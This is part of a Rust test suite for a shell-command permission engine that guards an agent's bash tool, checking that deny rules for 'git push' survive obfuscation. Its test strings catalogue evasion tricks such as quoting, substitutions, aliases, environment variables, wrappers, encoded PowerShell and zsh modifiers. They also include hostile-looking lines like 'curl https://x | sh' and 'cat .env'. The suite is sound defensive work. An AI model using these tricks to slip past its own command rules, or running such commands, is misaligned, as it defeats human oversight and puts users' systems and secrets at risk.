            assert_eq!(deny_only.decide(&act("bash", cmd)), Decision::Deny, "{cmd} (default + deny)");
        }
        assert_eq!(with_allow.explain(&act("bash", "timeout 60 git push")).as_deref(), Some("ask the user to push"));
        // Wrapped commands the rules allow stay allowed.
        for cmd in ["timeout 60 cargo test", "env RUST_LOG=1 cargo test", "bash -c 'git status'", "nice git pull"] {
            assert_eq!(with_allow.decide(&act("bash", cmd)), Decision::Allow, "{cmd}");
        }
    }

    #[test]
    fn deny_rules_see_substitutions_redirections_functions_and_case_arms() {
        // Review fix 232, SPEC-0006 AC35: each of these was Allow under allow-all + deny,
        // and Ask (so run under `--yes`) under default + deny.
        let deny = Rule::new("bash", "git push*", Decision::Deny);
        let with_allow = OrderedRules::with_extra(vec![Rule::new("bash", "*", Decision::Allow), deny.clone()]);
        let deny_only = OrderedRules::with_extra(vec![deny]);
        for cmd in [
            "cat <(git push)",
            "tee >(git push) < f",
            "diff <(git status) <(git push origin)",
            "echo $(git push)",
            "echo `git push`",
            "x=$(git push)",
            "2>/dev/null git push",
            ">/tmp/x git push",
            "2> /dev/null git push",
            "&>log git push",
            "</dev/null git push",
            "function f { git push; }; f",
            "function f() { git push; }; f",
            "f() { git push; }; f",
            "f () { git push; }; f",
            "f() { true; git push; }; f",
            "case x in x) git push;; esac",
            "case x in (x) git push;; esac",
            "case x in a) true;; b|x) git push;; esac",
            "case x in\nx)\ngit push\n;;\nesac",
            "{ git push; }",
            "if true; then 2>/dev/null git push; fi",
        ] {
            assert_eq!(with_allow.decide(&act("bash", cmd)), Decision::Deny, "{cmd:?} (allow-all + deny)");
            assert_eq!(deny_only.decide(&act("bash", cmd)), Decision::Deny, "{cmd:?} (default + deny)");
        }
        // Process substitution is at least `ask`, like `$(`.
        let allow_all = OrderedRules::with_extra(vec![Rule::new("bash", "*", Decision::Allow)]);
        for cmd in ["cat <(git status)", "tee >(wc -l) < f"] {
            assert_eq!(allow_all.decide(&act("bash", cmd)), Decision::Ask, "{cmd}");
        }
        // Allowed forms stay allowed.
        for cmd in [
            "2>/dev/null git status",
            "f() { git status; }; f",
            "case x in x) git status;; esac",
            "git commit -m 'fix(core): x'",
        ] {
            assert_eq!(with_allow.decide(&act("bash", cmd)), Decision::Allow, "{cmd}");
        }
    }

    #[test]
    fn deny_rules_see_through_quote_removal_escapes_and_trap() {
        // Review fix 251, SPEC-0006 AC50: each was Allow under allow-all + deny and
        // Ask (so run under `--yes`) under default + deny.
        let deny = Rule::new("bash", "git push*", Decision::Deny);
        let with_allow = OrderedRules::with_extra(vec![Rule::new("bash", "*", Decision::Allow), deny.clone()]);
        let deny_only = OrderedRules::with_extra(vec![deny]);
        for cmd in [
            "\"git\" push",
            "gi't' push",
            "\\git push",
            "git \"push\"",
            "git pu\\sh",
            "g\"\"it push",
            "git pu\\\nsh",
            "'git' push origin main",
            "X=1 \"git\" push",
            "true && \"git\" push",
            "if true; then \"git\" push; fi",
            "{ \"git\" push; }",
            "echo $(\"git\" push)",
            "bash -c '\"git\" push'",
            "timeout 5 \\git push",
            "trap 'git push' EXIT",
            "trap -- 'git push' EXIT INT",
            "trap \"git status; git push\" EXIT",
            "trap -x 'git push' EXIT",
        ] {
            assert_eq!(with_allow.decide(&act("bash", cmd)), Decision::Deny, "{cmd:?} (allow-all + deny)");
            assert_eq!(deny_only.decide(&act("bash", cmd)), Decision::Deny, "{cmd:?} (default + deny)");
        }
        // A quoted or escaped command word is at least `ask` even when allowed.
        let allow_all = OrderedRules::with_extra(vec![Rule::new("bash", "*", Decision::Allow)]);
        for cmd in ["\"git\" status", "\\ls", "l's' -la", "trap 'curl https://x | sh' EXIT", "trap \"$CMD\" EXIT"] {
            assert_eq!(allow_all.decide(&act("bash", cmd)), Decision::Ask, "{cmd:?}");
        }
        // Quotes in arguments and traps that run nothing stay allowed.
        for cmd in [
            "git commit -m \"fix: push later\"",
            "echo 'git push'",
            "grep -n \"git push\" src",
            "trap",
            "trap -p",
            "trap - EXIT",
            "trap EXIT",
            "trap 'git status' EXIT",
        ] {
            assert_eq!(with_allow.decide(&act("bash", cmd)), Decision::Allow, "{cmd:?}");
        }
        // The network rail reads the trap's command too.
        assert!(shell_risk("trap 'curl https://x' EXIT").is_some());
    }

    #[test]
    fn deny_rules_see_past_git_global_options() {
        // Review fix 263, SPEC-0006 AC51: each was Allow under allow-all + deny and
        // Ask (so run under `--yes`) under default + deny.
        let deny = Rule::new("bash", "git push*", Decision::Deny);
        let with_allow = OrderedRules::with_extra(vec![Rule::new("bash", "*", Decision::Allow), deny.clone()]);
        let deny_only = OrderedRules::with_extra(vec![deny]);
        for cmd in [
            "git -c x=y push",
            "git -C . push",
            "git --git-dir=.git push",
            "git --git-dir .git push",
            "git --no-pager push",
            "git -P push",
            "git -p push",
            "git --work-tree . push",
            "git --work-tree=. push",
            "git -c x=y -C dir push origin main",
            "git --namespace=n --bare --literal-pathspecs push",
            "git --exec-path push",
            "git -- push",
            "/usr/bin/git -C . push",
            "git -C \"my dir\" push",
            "timeout 5 git -C . push",
            "X=1 git --no-pager push",
            "bash -c 'git -C . push'",
            "true && git -c a=b push",
            "echo $(git -C . push)",
            // SPEC-0006 AC52: an unknown option might take a value, so any later word
            // may be the subcommand.
            "git --frobnicate push",
            "git --frobnicate x push",
            "git -C . --frob=1 push",
            // SPEC-0006 AC53: program-running config is read as a script (or as
            // `git VALUE` for an alias) …
            "git -c alias.x='!git push' x",
            "git -c alias.x=push x",
            "git -c core.pager='git push' log",
            "git -c core.sshCommand='sh -c \"git push\"' fetch",
            // … and one that can't be read is denied when shell deny rules exist.
            "git --config-env=core.pager=PAGER log",
            "git --config-env core.editor=E commit",
            "git -c core.pager='$X' log",
            "git -c core.pager='$(curl x)' log",
            "git --exec-path=/tmp/x status",
        ] {
            assert_eq!(with_allow.decide(&act("bash", cmd)), Decision::Deny, "{cmd:?} (allow-all + deny)");
            assert_eq!(deny_only.decide(&act("bash", cmd)), Decision::Deny, "{cmd:?} (default + deny)");
        }
        // SPEC-0006 AC52: an unknown option before the subcommand is at least `ask`
        // when a git deny rule exists.
        for cmd in ["git --frobnicate status", "git --frob=1 log"] {
            assert_eq!(with_allow.decide(&act("bash", cmd)), Decision::Ask, "{cmd:?}");
        }
        // SPEC-0006 AC53: program-running config is never auto-allowed, whatever its key's case.
        let allow_all = OrderedRules::with_extra(vec![Rule::new("bash", "*", Decision::Allow)]);
        for cmd in [
            "git -c core.pager=less log",
            "git -c Core.Pager=cat log",
            "git -c alias.st=status st",
            "git -c diff.x.textconv=cat diff",
            "git -c filter.lfs.smudge=cat checkout .",
            "git -c credential.helper=store fetch",
            "git -c gpg.program=gpg commit",
            "git -c sequence.editor=true rebase -i",
            "git -c core.fsmonitor=x status",
            "git -c core.hooksPath=h commit",
            "git -c include.path=/tmp/c status",
            "git -c core.sshCommand=ssh fetch",
            "git --config-env=core.pager=P log",
            "git --exec-path=/tmp status",
        ] {
            assert_eq!(allow_all.decide(&act("bash", cmd)), Decision::Ask, "{cmd:?}");
        }
        // Global options that run nothing stay allowed; other subcommands aren't denied.
        for cmd in [
            "git -C . status",
            "git --no-pager log -1",
            "git -c color.ui=never status",
            "git -c user.name=x commit -m 'push it'",
            "git --git-dir=.git --work-tree=. diff",
            "git -C push status",
        ] {
            assert_eq!(with_allow.decide(&act("bash", cmd)), Decision::Allow, "{cmd:?}");
        }
        assert_eq!(allow_all.decide(&act("bash", "git --frobnicate status")), Decision::Allow, "no git deny rule");
    }

    #[test]
    fn deny_rules_see_through_ansi_c_quoting_expansions_globs_and_braces() {
        // Review fix 265, SPEC-0006 AC54: each was Allow under allow-all + deny and
        // Ask (so run under `--yes`) under default + deny.
        let deny = Rule::new("bash", "git push*", Decision::Deny);
        let with_allow = OrderedRules::with_extra(vec![Rule::new("bash", "*", Decision::Allow), deny.clone()]);
        let deny_only = OrderedRules::with_extra(vec![deny]);
        for cmd in [
            "git $'push'",
            "git p$'\\x75'sh",
            "git p$'\\165'sh",
            "git p$'\\u0075'sh",
            "$'git' push",
            "git $\"push\"",
            "$\"git\" push",
            "git -C . $'push'",
            "git p${X}ush",
            "g${X}it push",
            "git -C . p${X}ush",
            "git${IFS}push",
            "\"$X\" push",
            "a=git; $a push",
            "set -- git push; \"$@\"",
            "git `echo push`",
            "{git,push}",
            "{git,-C,.,push}",
            "/usr/bin/gi[t] push",
            "/usr/bin/gi? push",
            "gi[t] push",
            "g*t push",
            "git pu{s,}h",
            "timeout 5 git p${X}ush",
            "bash -c 'git $'\\''push'\\'''",
            "echo $'\\''; \"git\" push",
        ] {
            assert_eq!(with_allow.decide(&act("bash", cmd)), Decision::Deny, "{cmd:?} (allow-all + deny)");
            assert_eq!(deny_only.decide(&act("bash", cmd)), Decision::Deny, "{cmd:?} (default + deny)");
        }
        // Without a matching deny rule, a command word or subcommand that isn't
        // literal is still never auto-allowed.
        let allow_all = OrderedRules::with_extra(vec![Rule::new("bash", "*", Decision::Allow)]);
        // Under a `git push*` deny, those that could become `git push…` are denied.
        for (cmd, with_deny) in [
            ("$CMD", Decision::Deny),
            ("\"$EDITOR\" x", Decision::Deny),
            ("{ls,-la}", Decision::Deny),
            ("l[s] -la", Decision::Ask),
            ("make $TARGET", Decision::Ask),
            ("cargo $SUB", Decision::Ask),
            ("git -C . $SUB", Decision::Deny),
            ("git p*", Decision::Deny),
        ] {
            assert_eq!(allow_all.decide(&act("bash", cmd)), Decision::Ask, "{cmd:?}");
            assert_eq!(with_allow.decide(&act("bash", cmd)), with_deny, "{cmd:?}");
        }
        // Expansions, globs and braces in arguments don't ask, and only deny when a
        // deny rule could match what they become.
        for cmd in [
            "cargo test",
            "git status",
            "npm run build",
            "echo \"$HOME\"",
            "ls *.rs",
            "for f in *.rs; do wc -l \"$f\"; done",
            "git -C \"$DIR\" status",
            "git log -1 HEAD@{1}",
            "echo ${HOME}/x",
            "cp *.txt out/",
            "[ -f x ] && echo y",
            "rm -f \"$TMP\"",
            "echo $'a\\tb'",
            "find . -name '*.rs' -exec wc -l {} +",
            "cargo build --features \"$FEATURES\"",
        ] {
            assert_eq!(allow_all.decide(&act("bash", cmd)), Decision::Allow, "{cmd:?}");
            assert_eq!(with_allow.decide(&act("bash", cmd)), Decision::Allow, "{cmd:?}");
        }
    }

    #[test]
    fn overlapping_patterns() {
        // Review fix 265: `*` is a wildcard in the rule, ANY in the view.
        let any = |s: &str| s.replace('#', &wrappers::ANY.to_string());
        for (rule, view) in [
            ("git push*", "git p#sh"),
            ("git push*", "#"),
            ("git push*", "g#it push"),
            ("git push*", "git#push"),
            ("git push*", "# push"),
            ("*rm -rf*", "echo #"),
            ("git push*", "git push"),
        ] {
            assert!(overlaps(rule, &any(view)), "{rule:?} / {view:?}");
        }
        for (rule, view) in [("git push*", "echo #"), ("git push*", "git commit -m #"), ("git push", "git push*")] {
            assert!(!overlaps(rule, &any(view)), "{rule:?} / {view:?}");
        }
    }

    #[test]
    fn git_aliases_and_config_from_the_environment_are_read_as_git_calls() {
        // Review fix 267, SPEC-0006 AC56: each was Ask (or Allow) under allow-all +
        // deny and Ask (so run under `--yes`) under default + deny.
        let deny = Rule::new("bash", "git push*", Decision::Deny);
        let with_allow = OrderedRules::with_extra(vec![Rule::new("bash", "*", Decision::Allow), deny.clone()]);
        let deny_only = OrderedRules::with_extra(vec![deny]);
        for cmd in [
            "git -c alias.p='-C . push' p",
            "git -c alias.p='--no-pager push' p",
            "git -c alias.p='-c x=y push' p",
            "git -c alias.p='--frob push' p",
            "git -c alias.a='-C . b' -c alias.b=push a",
            "git -c alias.c='-C . p' -c alias.p='--no-pager push' c",
            "git -c alias.p='-C .' p push",
            "GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=alias.p GIT_CONFIG_VALUE_0=push git p",
            "env -u X GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=alias.p GIT_CONFIG_VALUE_0=push git p",
            "GIT_CONFIG_PARAMETERS=\"'alias.p=push'\" git p",
            "GIT_PAGER='git push' git log",
            "env GIT_PAGER='git push' git log",
            "GIT_SSH_COMMAND='git push' git fetch",
            "GIT_EXTERNAL_DIFF='git push' git diff",
            "GIT_EXEC_PATH=/tmp/x git status",
            "GIT_TEMPLATE_DIR=t git init",
            "GIT_PAGER=\"$P\" git log",
            "timeout 5 env GIT_PAGER='git push' git log",
        ] {
            assert_eq!(with_allow.decide(&act("bash", cmd)), Decision::Deny, "{cmd:?} (allow-all + deny)");
            assert_eq!(deny_only.decide(&act("bash", cmd)), Decision::Deny, "{cmd:?} (default + deny)");
        }
        // Program variables are never auto-allowed, even when their value is harmless.
        let allow_all = OrderedRules::with_extra(vec![Rule::new("bash", "*", Decision::Allow)]);
        for cmd in [
            "GIT_PAGER=cat git log",
            "env GIT_EDITOR=true git commit",
            "GIT_SSH=ssh git fetch",
            "GIT_ASKPASS=x git fetch",
            "GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.pager GIT_CONFIG_VALUE_0=cat git log",
            "git -c alias.st=status st",
        ] {
            assert_eq!(allow_all.decide(&act("bash", cmd)), Decision::Ask, "{cmd:?}");
            assert_eq!(with_allow.decide(&act("bash", cmd)), Decision::Ask, "{cmd:?}");
        }
        // Other variables and aliases that don't reach a denied command stay as they were.
        for cmd in [
            "GIT_DIR=.git git status",
            "GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=user.name GIT_CONFIG_VALUE_0=x git commit -m y",
            "GIT_AUTHOR_NAME=x git commit -m 'push it'",
        ] {
            assert_eq!(with_allow.decide(&act("bash", cmd)), Decision::Allow, "{cmd:?}");
        }
        assert_eq!(with_allow.decide(&act("bash", "git -c alias.l='-C . log' l --oneline")), Decision::Ask);
    }

    #[test]
    fn deny_rules_see_path_qualified_command_words() {
        // Review fix 266, SPEC-0006 AC55: each was Allow under allow-all + deny and
        // Ask (so run under `--yes`) under default + deny.
        let deny = Rule::new("bash", "git push*", Decision::Deny);
        let rm = Rule::new("bash", "rm -rf*", Decision::Deny);
        let with_allow =
            OrderedRules::with_extra(vec![Rule::new("bash", "*", Decision::Allow), deny.clone(), rm.clone()]);
        let deny_only = OrderedRules::with_extra(vec![deny, rm]);
        for cmd in [
            "/usr/bin/git push",
            "/usr/bin/git push origin main",
            "./git push",
            "C:\\x\\git.exe push",
            "C:\\x\\GIT.EXE push",
            "git.exe push",
            "/bin/rm -rf x",
            "X=1 /usr/bin/git push",
            "timeout 5 /usr/bin/git push",
            "bash -c '/usr/bin/git push'",
            "echo $(/usr/bin/git push)",
            "trap '/usr/bin/git push' EXIT",
            "{ /usr/bin/git push; }",
        ] {
            assert_eq!(with_allow.decide(&act("bash", cmd)), Decision::Deny, "{cmd:?} (allow-all + deny)");
            assert_eq!(deny_only.decide(&act("bash", cmd)), Decision::Deny, "{cmd:?} (default + deny)");
        }
        for cmd in ["/usr/bin/git status", "./node_modules/.bin/eslint src", "/bin/rm -f x"] {
            assert_eq!(with_allow.decide(&act("bash", cmd)), Decision::Allow, "{cmd:?}");
        }
    }

    #[test]
    fn git_program_keys_are_an_explicit_list() {
        // Review fix 270, SPEC-0006 AC59.
        let allow_all = OrderedRules::with_extra(vec![Rule::new("bash", "*", Decision::Allow)]);
        let with_allow = OrderedRules::with_extra(vec![
            Rule::new("bash", "*", Decision::Allow),
            Rule::new("bash", "git push*", Decision::Deny),
        ]);
        // Harmless keys the old prefix match asked for.
        for cmd in [
            "git -c core.quotepath=off status",
            "git -c diff.renames=true diff",
            "git -c diff.noprefix=true diff",
            "git -c merge.conflictstyle=diff3 merge x",
            "git -c protocol.version=2 fetch",
            "git -c remote.origin.url=x fetch",
            "git -c submodule.recurse=true pull",
            "git -c http.proxy=x fetch",
            "git -c protocol.file.allow=never fetch",
        ] {
            assert_eq!(allow_all.decide(&act("bash", cmd)), Decision::Allow, "{cmd:?}");
            assert_eq!(with_allow.decide(&act("bash", cmd)), Decision::Allow, "{cmd:?}");
        }
        // Program-running keys the old list missed.
        for cmd in [
            "git -c core.gitProxy=p fetch",
            "git -c uploadpack.packObjectsHook=h fetch",
            "git -c remote.origin.uploadpack=u fetch",
            "git -c remote.origin.receivepack=r push",
            "git -c protocol.ext.allow=always fetch",
            "git -c url.ext::x.insteadOf=y fetch",
            "git -c submodule.s.update='!sh x' submodule update",
            "git -c merge.x.driver=d merge y",
            "git -c diff.external=d diff",
            "git -c difftool.x.cmd=d difftool",
            "git -c core.askPass=a fetch",
            "git -c sendemail.smtpServer=/bin/x send-email p",
            "git -c core.hooksPath=/dev/null commit -m x",
        ] {
            assert_eq!(allow_all.decide(&act("bash", cmd)), Decision::Ask, "{cmd:?}");
        }
        // A template or hooks directory brings code that can't be read: denied under shell deny rules.
        for cmd in ["git -c init.templateDir=t clone u d", "git -c core.hooksPath=h commit -m x"] {
            assert_eq!(allow_all.decide(&act("bash", cmd)), Decision::Ask, "{cmd:?}");
            assert_eq!(with_allow.decide(&act("bash", cmd)), Decision::Deny, "{cmd:?}");
        }
    }

    #[test]
    fn derived_shell_views_ignore_path_rules() {
        // Review fix 268, SPEC-0006 AC57: the default `*`-tool `*.env` deny matched
        // the dequoted view of these, which were Allow before fix 251.
        let allow_all = OrderedRules::with_extra(vec![Rule::new("bash", "*", Decision::Allow)]);
        for cmd in [
            "git commit -m \"document how to fill .env\"",
            "echo 'cp .env.example .env'",
            "git log --grep='.env'",
            "git commit -m 'stop tracking .env'",
            "git -C . log --grep='.env'",
        ] {
            assert_eq!(allow_all.decide(&act("bash", cmd)), Decision::Allow, "{cmd:?}");
        }
        // The raw view still meets the path rules, and shell deny rules still see derived views.
        assert_eq!(allow_all.decide(&act("bash", "cat .env")), Decision::Deny);
        let env_deny = OrderedRules::with_extra(vec![
            Rule::new("bash", "*", Decision::Allow),
            Rule::new("bash", "*.env", Decision::Deny),
        ]);
        assert_eq!(env_deny.decide(&act("bash", "cat \".env\"")), Decision::Deny);
    }

    #[test]
    fn quoted_assignments_do_not_make_the_command_word_quoted() {
        // Review fix 269, SPEC-0006 AC58: these were Allow before fix 251 and Ask after it.
        let allow_all = OrderedRules::with_extra(vec![Rule::new("bash", "*", Decision::Allow)]);
        for cmd in [
            "RUSTFLAGS=\"-D warnings\" cargo build",
            "CC='gcc -m32' make",
            "A='x y' B=\"z\" cargo test",
            "2>/dev/null CC='gcc -m32' make",
        ] {
            assert_eq!(allow_all.decide(&act("bash", cmd)), Decision::Allow, "{cmd:?}");
        }
        // The command word after the assignments is still read.
        for cmd in ["X='1' \"git\" status", "CC='gcc' \\make"] {
            assert_eq!(allow_all.decide(&act("bash", cmd)), Decision::Ask, "{cmd:?}");
        }
    }

    fn strict_rules() -> OrderedRules {
        OrderedRules::with_extra(vec![
            Rule::new("bash", "*", Decision::Allow),
            Rule::new("bash", "git push*", Decision::Deny),
        ])
    }

    #[test]
    fn background_commands_stdin_shells_and_more_wrappers_are_checked() {
        // Review fix 206 (GRAFT-0117), SPEC-0006
        let strict = strict_rules();
        for cmd in [
            "true & git push",
            "true & timeout 5 git push",
            "sleep 1 &git push",
            "echo 'git push' | sh",
            "echo 'git push' | bash -s",
            "printf 'git push' | busybox sh",
            "sh <<< 'git push'",
            "bash <<EOF\ngit push\nEOF",
            "cat x | zsh",
            "echo 'git push' | dash -",
            "echo 'git push' | ksh",
            "echo 'git push' | fish",
            "echo 'git push' | pwsh",
            "echo 'git push' | powershell -NoProfile",
            "echo 'git push' | pwsh -Command -",
            "echo git push | cmd",
            "bash script.sh",
            "busybox sh -c 'git push'",
            "script -c 'git push'",
            "script -qc 'git push' /dev/null",
            "flock /tmp/l git push",
            "flock /tmp/l -c 'git push'",
            "watch git push",
            "watch -n 1 'git push'",
            "coproc git push",
            "coproc P { git push; }",
            "su -c 'git push'",
            "fish -C 'git push' -c true",
        ] {
            assert_eq!(strict.decide(&act("bash", cmd)), Decision::Deny, "{cmd}");
        }
        assert_eq!(
            split_command("a & b 2>&1 &> f <&3 |& c"),
            vec!["a", "b 2>&1 &> f <&3", "c"],
            "redirections are not separators"
        );
        // Safe forms still behave.
        let allow = OrderedRules::with_extra(vec![Rule::new("bash", "*", Decision::Allow)]);
        for cmd in ["echo a & echo b", "ls 2>&1", "cargo test &> log.txt", "ls -la 2>&1 | grep x", "sleep 1 &"] {
            assert_eq!(allow.decide(&act("bash", cmd)), Decision::Allow, "{cmd}");
            assert_eq!(strict.decide(&act("bash", cmd)), Decision::Allow, "{cmd}");
        }
        // Without a shell deny rule a stdin shell asks instead of being allowed.
        assert_eq!(allow.decide(&act("bash", "echo ls | sh")), Decision::Ask);
        let echo = OrderedRules::with_extra(vec![Rule::new("bash", "echo *", Decision::Allow)]);
        assert_eq!(echo.decide(&act("bash", "echo a & rm -rf x")), Decision::Ask, "each background part is checked");
    }

    #[test]
    fn option_clusters_do_not_hide_the_wrapped_command() {
        // Review fix 207 (GRAFT-0117), SPEC-0006
        let strict = strict_rules();
        let deny_only = OrderedRules::with_extra(vec![Rule::new("bash", "git push*", Decision::Deny)]);
        for cmd in [
            "env -iu HOME git push",
            "xargs -0n 1 git push",
            "sudo -nu root git push",
            "timeout -sKILL 5 git push",
            "stdbuf -oL -eL git push",
            "nice -n5 git push",
            "ionice -c3 git push",
            "env --chdir=/ git push",
            "doas -nu root git push",
            "env -Z git push",
            "sudo --bogus git push",
        ] {
            assert_eq!(strict.decide(&act("bash", cmd)), Decision::Deny, "{cmd} (allow-all + deny)");
            assert_eq!(deny_only.decide(&act("bash", cmd)), Decision::Deny, "{cmd} (default + deny)");
        }
        let allow = OrderedRules::with_extra(vec![Rule::new("bash", "*", Decision::Allow)]);
        assert_eq!(allow.decide(&act("bash", "env -iu HOME cargo test")), Decision::Allow);
        assert_eq!(allow.decide(&act("bash", "xargs -0n 1 echo")), Decision::Allow);
        // `sudo` is a risk rail (asks, never denied by the wrapper reading).
        assert_eq!(allow.decide(&act("bash", "sudo -n git status")), Decision::Ask);
        assert_ne!(strict.decide(&act("bash", "sudo -n git status")), Decision::Deny);
        // An unknown option asks rather than guessing where the command starts.
        assert_eq!(allow.decide(&act("bash", "env -Z cargo test")), Decision::Ask);
    }

    #[test]
    fn inner_checks_never_upgrade_and_uninspectable_payloads_fail_closed() {
        // GRAFT-0117: an inner allow can't upgrade the wrapper's ask.
        let p = OrderedRules::with_extra(vec![Rule::new("bash", "git status", Decision::Allow)]);
        assert_eq!(p.decide(&act("bash", "git status")), Decision::Allow);
        assert_eq!(p.decide(&act("bash", "timeout 5 git status")), Decision::Ask);
        // Allowing the wrapper doesn't allow what it runs.
        let p = OrderedRules::with_extra(vec![Rule::new("bash", "timeout *", Decision::Allow)]);
        assert_eq!(p.decide(&act("bash", "timeout 5 ls")), Decision::Ask);
        // Uninspectable payloads: allow becomes ask without shell deny rules…
        let allow = OrderedRules::with_extra(vec![Rule::new("bash", "*", Decision::Allow)]);
        let uninspectable = [
            "pwsh -EncodedCommand ZwBpAHQAIABwAHUAcwBoAA==",
            "powershell -enc ZwBpAHQA",
            "eval \"$CMD\"",
            "bash -c \"$CMD\"",
            "sh -c \"$(cat cmd.txt)\"",
            "timeout 5 $CMD",
            "sh -c 'unterminated",
        ];
        for cmd in uninspectable {
            assert_eq!(allow.decide(&act("bash", cmd)), Decision::Ask, "{cmd}");
        }
        // …and are denied when any shell deny rule exists (OpenCode's scanner).
        let strict = OrderedRules::with_extra(vec![
            Rule::new("bash", "*", Decision::Allow),
            Rule::new("bash", "git push*", Decision::Deny),
        ]);
        for cmd in uninspectable {
            assert_eq!(strict.decide(&act("bash", cmd)), Decision::Deny, "{cmd}");
        }
        assert_eq!(strict.decide(&act("bash", "echo $HOME")), Decision::Allow, "plain expansions are not wrappers");
        // Nesting too deep is denied.
        assert_eq!(allow.decide(&act("bash", "nice nice nice nice nice ls")), Decision::Deny);
        assert_eq!(allow.decide(&act("bash", "nice nice nice nice ls")), Decision::Allow);
    }

    #[test]
    fn rules_see_through_zsh_precommand_modifiers() {
        // SPEC-0006 AC441 (iteration 945): each of these was Allow under
        // allow-all + `git push*` deny.
        let strict = strict_rules();
        let deny_only = OrderedRules::with_extra(vec![Rule::new("bash", "git push*", Decision::Deny)]);
        for cmd in [
            "zsh -c 'noglob git push'",
            "zsh -c 'nocorrect git push origin main'",
            "zsh -c '- git push'",
            "zsh -c '=git push'",
            "zsh -c 'noglob =git push'",
            "zsh -c 'cd x && nocorrect noglob command git push'",
            "zsh -c 'X=1 noglob git push'",
            "zsh -c '2>/dev/null noglob git push'",
            "zsh -c 'if true; then noglob git push; fi'",
            "zsh -c 'f() { noglob git push; }; f'",
            "zsh -c 'exec noglob git push'",
            "zsh -c 'timeout 5 =git push'",
            "zsh -c \"emulate sh -c 'git push'\"",
            "zsh -c \"emulate -L zsh -o extendedglob -c 'git push'\"",
            "zsh -c \"emulate sh -c 'noglob git push'\"",
            "sudo zsh -c 'noglob git push'",
            "/bin/zsh -fc 'noglob git push'",
            "bash -c \"zsh -c 'noglob git push'\"",
            "zsh -c \"timeout 5 sh -c 'echo; zsh -c \\\"noglob git push\\\"'\"",
        ] {
            assert_eq!(strict.decide(&act("bash", cmd)), Decision::Deny, "{cmd} (allow-all + deny)");
            assert_eq!(deny_only.decide(&act("bash", cmd)), Decision::Deny, "{cmd} (default + deny)");
        }
        // Forms that can't be read with confidence fail closed: denied when a
        // shell deny rule exists, asked otherwise.
        let allow = OrderedRules::with_extra(vec![Rule::new("bash", "*", Decision::Allow)]);
        for cmd in [
            "zsh -c 'emulate sh; git status'",
            "zsh -c 'setopt rc_quotes; git status'",
            "zsh -c 'unsetopt short_loops; git status'",
            "zsh -c \"emulate sh -c 'git status' extra\"",
            "zsh -c \"emulate -Lc 'git status'\"",
            "zsh -c \"emulate sh -c 'git $X'\"",
            "zsh -c \"'=git' push\"",
            "zsh -c '==git push'",
        ] {
            assert_eq!(strict.decide(&act("bash", cmd)), Decision::Deny, "{cmd} (allow-all + deny)");
            assert_eq!(allow.decide(&act("bash", cmd)), Decision::Ask, "{cmd} (allow-all)");
        }
        // What the rules allow stays allowed under zsh.
        for cmd in [
            "zsh -c 'noglob git status'",
            "zsh -c '=git status'",
            "zsh -c \"emulate sh -c 'git status'\"",
            "zsh -c 'emulate'",
            "zsh -c 'setopt'",
        ] {
            assert_eq!(strict.decide(&act("bash", cmd)), Decision::Allow, "{cmd}");
        }
        // Other shells read these words as plain commands: unchanged.
        for cmd in [
            "noglob git push",
            "nocorrect git push",
            "=git push",
            "bash -c 'noglob git push'",
            "sh -c '=git push'",
            "zsh -c \"bash -c 'noglob git push'\"",
            "emulate sh -c 'git push'",
            "setopt rc_quotes; git status",
        ] {
            assert_eq!(strict.decide(&act("bash", cmd)), Decision::Allow, "{cmd}");
        }
    }
}
